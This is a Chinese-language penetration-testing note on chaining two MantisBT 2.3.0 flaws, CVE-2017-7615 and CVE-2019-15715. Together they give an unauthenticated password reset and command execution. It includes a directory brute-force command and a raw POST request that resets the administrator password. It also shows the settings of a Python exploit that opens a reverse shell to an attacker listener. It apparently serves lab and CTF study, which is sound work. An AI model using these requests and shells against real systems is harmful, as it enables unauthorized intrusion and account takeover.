# 💥 MantisBT 未授權密碼重設與命令注入 RCE (mantisbt-rce)

本文件說明 MantisBT 2.3.0 的未授權密碼重設漏洞（CVE-2017-7615）與管理員後台命令注入漏洞（CVE-2019-15715）之成因、檢測方法與串聯利用技巧。

---

## 🔍 漏洞成因與原理

MantisBT（Mantis Bug Tracker）是一款常見的開源 PHP 缺陷追蹤系統。在早期版本（如 `2.3.0`）中存在以下兩個關鍵漏洞，串聯後可達成未授權遠端代碼執行（Unauthenticated RCE）：

1. **Pre-Auth Password Reset（CVE-2017-7615）**：
   MantisBT 的密碼重設頁面（`/mantisbt/account_update.php`）在未完整驗證帳號重設 Token 的情況下，允許攻擊者直接透過 `verify_user_id` 指定目標帳號（例如 `1` 為 `administrator`）並重設其密碼。
2. **Authenticated Command Injection（CVE-2019-15715）**：
   取得管理員權限後，MantisBT 的設定／組態功能未對輸入參數進行嚴格過濾，導致管理員可注入系統命令並取得 `www-data` 權限的遠端 Shell。

> [!NOTE]
> 在滲透測試中，若同時發現 `/mantisbt/config/` 下的設定檔洩漏（如 `a.txt` 洩漏資料庫連線憑證）與資料庫管理工具（如 `/adminer.php`），亦可直接登入資料庫讀取 `mantis_user_table` 中的使用者資料與 `cookie_string` 接管會話。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
檢查 MantisBT 版本與公開路徑（可透過目錄爆破發現 `/mantisbt/` 與 `/mantisbt/config/`）：
```bash
feroxbuster -u http://<Target-IP>/ -w /usr/share/wordlists/dirb/big.txt -k --quiet -s 200
```
若取得資料庫憑證並登入資料庫（或使用 Cookie 存取 `/mantisbt/admin/`），可確認版本資訊（如 `MantisBT Version 2.3.0`）。

### 2. 基本利用方法

#### A. 未授權重設 Administrator 密碼 (CVE-2017-7615)
對 `/mantisbt/account_update.php` 發送 POST 請求，指定 `verify_user_id=1` 重設管理員密碼：
```http
POST /mantisbt/account_update.php HTTP/1.1
Host: <Target-IP>
Content-Type: application/x-www-form-urlencoded

verify_user_id=1&account_update_token=<TOKEN>&realname=XiBejMub&password=123&password_confirm=123
```

#### B. 串聯命令注入取得 Reverse Shell (CVE-2019-15715)
使用公開 Python Exploit 串聯 CVE-2017-7615 與 CVE-2019-15715，修改 `__init__` 中的目標與反彈 Shell 參數後執行：
```python
self.RHOST = "<Target-IP>"
self.RPORT = "80"
self.LHOST = "<Attacker-IP>"
self.LPORT = "4444"
self.verify_user_id = "1"
self.realname = "administrator"
self.passwd = "123"
self.mantisLoc = "/mantisbt"
```
在攻擊機開啟 `nc -lvnp 4444` 監聽，執行 Exploit 後即可取得 `www-data` 權限的互動式 Shell。

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Tre]]（透過目錄爆破發現 `/mantisbt/config/a.txt` 與 `/adminer.php`，可選擇串聯 CVE-2017-7615 與 CVE-2019-15715 取得 `www-data` Shell，或從資料庫 `mantis_user_table` 直接取得 `tre` 密碼登入 SSH）。
